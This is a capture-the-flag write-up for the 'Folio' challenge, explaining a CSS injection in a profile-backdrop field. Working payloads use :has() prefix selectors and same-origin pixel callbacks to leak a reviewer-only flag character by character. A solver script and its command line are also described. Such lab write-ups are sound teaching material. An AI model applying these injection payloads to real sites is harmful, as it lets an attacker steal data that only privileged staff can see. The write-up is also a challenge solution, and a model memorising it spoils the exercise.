# Folio Writeup

## Overview

The goal is to leak a secret that only exists inside a privileged reviewer's
view of a profile page. Exploring Folio, you register a creator account and find
**Settings → Appearance**, the page for customising a profile's branding.

The page exposes only normal inputs — accent colour, corner style, and a
**Profile backdrop** — with no raw stylesheet editor. Changing these and
inspecting the resulting public profile, where Folio emits a single generated
theme rule for the profile hero, shows that the backdrop value is the one field
that reaches the page as raw stylesheet text.

![Settings → Appearance exposes the Profile backdrop control, not a stylesheet editor.](images/01-appearance.png)

The only way to read the secret is to inject CSS through the backdrop so that a
match on the reviewer-only DOM triggers an observable, same-origin network
request.

## The vulnerability

Folio turns the backdrop into a single CSS value inside one generated rule:

```css
.profile-hero {
	--folio-backdrop: USER_VALUE;
}
```

Two things make this injectable:

1. The value is interpolated as raw stylesheet text, not escaped. The template
   emits `--folio-backdrop:{{ profile_backdrop | safe }};`, so a crafted value
   can close the declaration and the rule, append entirely new rules, then
   reopen the original rule so the generated stylesheet stays valid.
2. The backdrop is the only field the backend does not validate as a colour or
   gradient. It is checked only for length (a character cap) and for the absence
   of `<`/`>`. So the payload must be pure CSS, never HTML — but CSS is enough.

A value of:

```text
#eef2ef;} INJECTED_RULES .profile-hero{--folio-backdrop:#eef2ef
```

renders as:

```css
.profile-hero {
	--folio-backdrop: #eef2ef;
}
INJECTED_RULES .profile-hero {
	--folio-backdrop: #eef2ef;
}
```

![The public profile with the injected rule applied: the hero banner is restyled and a marker element is painted, proving arbitrary CSS reached the page.](images/02-injected-rule.png)

## The reviewer-only secret

Profiles can be reported from the **More** menu. Reading **Help Center → Profile
reporting and review**, players learn that staff review renders the _same_
profile with saved branding enabled, in a privileged browser, and that the
internal surface carries review-only metadata the public page never receives.
The help page's sanitized HTML sample deliberately omits those annotations.

Inspecting Folio's ordinary public stylesheet reveals the breadcrumb — a
compatibility rule that names the staff-only attribute:

```css
.profile-card[data-review-state="manual"],
.profile-card[data-verification] { ... }
```

In the staff render, and only there, the profile card gains the flag:

```html
<div class="profile-card" data-review-state="manual" data-verification="CYBLTZ2026{...}">
```

![The Help Center page describing staff review and its review-only metadata.](images/03-help-review.png)

Because this attribute is absent from the player's own view, it cannot be read
directly — it has to be leaked through the reviewer's browser.

## The read-back channel

Opening **Insights**, players find that Folio documents a same-origin tagged
campaign pixel, and logs every request to it in the creator's activity:

```text
/media/pixel/<account-key>/<tag>.gif
```

Each unique `<tag>` that gets requested shows up as an event in Insights. This
is the oracle's answer channel: if a request for a tag appears, the condition
that referenced it was true during the staff render.

![Insights shows the account's campaign pixel key and its recent tagged events.](images/04-insights.png)

## The oracle rule

The backdrop can only carry CSS, so instead of script we build a blind CSS
oracle: a rule whose callback pixel is fetched only when a condition on the
staff-only DOM is true. Any element rendered in the staff view fetches its
`content`/`background` image, so the callback is placed on a pseudo-element of an
always-present element and gated on the secret with `:has()`:

```css
body:has(.profile-card[data-verification^="CYBLTZ2026{x"])
	.profile-card:before {
	content: url(/media/pixel/ACCOUNT_KEY/probe-x.gif);
}
```

The value closes the intended rule with `;}`, adds oracle rules, then ends with
`.profile-hero{--folio-backdrop:#eef2ef` so the `;}` Folio appends closes a valid
declaration. One backdrop value therefore looks like:

```text
#eef2ef;}body:has(.profile-card[data-verification^="CYBLTZ2026{x"]) .profile-card:before{content:url(/media/pixel/ACCOUNT_KEY/probe-x.gif)}.profile-hero{--folio-backdrop:#eef2ef
```

![The crafted oracle payload entered in the Profile backdrop field on Settings → Appearance.](images/05-payload-submit.png)

One wrinkle matters when packing several oracle rules into one report: rules that
paint the _same_ box collide, and only the last one in source order keeps its
`content`. So each rule in a report is given a different `(element, pseudo)` box
from a pool of elements that always exist in the staff render. With distinct
boxes, every condition that holds during a single render fetches its own pixel.

## Why brute force alone is too slow

Reporting the profile makes a Trust & Safety worker load it in the staff
context, where `data-verification` is present; if an injected prefix matches,
that rule paints, Chromium fetches its pixel, and the tag lands in Insights.

The naive approach is one `^=` prefix rule per printable character for the
current position, all in one report, so a single review tests a whole position.
Folio caps the backdrop length so that a full printable charset (~85 rules) no
longer fits one report — it would need several reports per position, which is
slow and inelegant. The budget still comfortably fits ~25 rules in one report,
which is the opening for a smarter approach.

## Alphabet reduction

The secret's character set is much smaller than the printable charset, so
discover it first, then brute force each position over only those characters.

**Phase 1 — discover present characters.** A substring selector matches when the
value contains a character anywhere:

```css
body:has(.profile-card[data-verification*="L"]) .profile-hero:before {
	content: url(/media/pixel/ACCOUNT_KEY/present-L.gif);
}
```

One such rule per candidate, batched to fit the budget, sweeps the whole
printable charset in a handful of reports and returns exactly the distinct
characters in the flag — around twenty for a typical flag. Attribute-value
matching on `data-*` is case-sensitive, so `L` and `l` are distinguished and
case is recovered.

**Phase 2 — walk the flag.** For each position, emit one `^=` prefix rule per
_present_ character (plus the terminator). That set now fits in a single report,
so each position costs one staff render. Extend the known prefix by the character
whose tag fired, and repeat until the terminating `}` is recovered.

![The matching pixel tag appearing in Insights after a staff review.](images/06-callback-hit.png)

## Running the solver

`sol/solve.py` automates the full loop:

```bash
python solve.py http://localhost:22019 --timeout 45 --review-attempts 3
```

It registers a fresh creator account, reads its pixel key from Insights, verifies
the oracle is reachable, discovers the present characters, then brute-forces each
position over that reduced set, reporting its own profile to trigger a staff
render and polling Insights for matching tags.

Useful flags: `--prefix` (known start, default `CYBLTZ2026{`), `--probe-charset`
(phase-1 candidates), `--terminator` (default `}`), `--max-css` (backdrop budget,
default matches the server), `--review-attempts` (retries per report), and
`--timeout` (seconds to wait for a callback).

## Challenge boundary

The intended issue is the interaction of four things:

- unsafe server-side generation of profile styling from a branding field;
- review-only DOM metadata present only in the staff render;
- an authenticated staff browser that renders the creator's branding; and
- an observable same-origin image-request channel.

The review bot only navigates to local Folio profile routes, and the CSP
restricts resource loading to the application itself — which is why the oracle
must be same-origin. An external-exfil bypass is not the path.
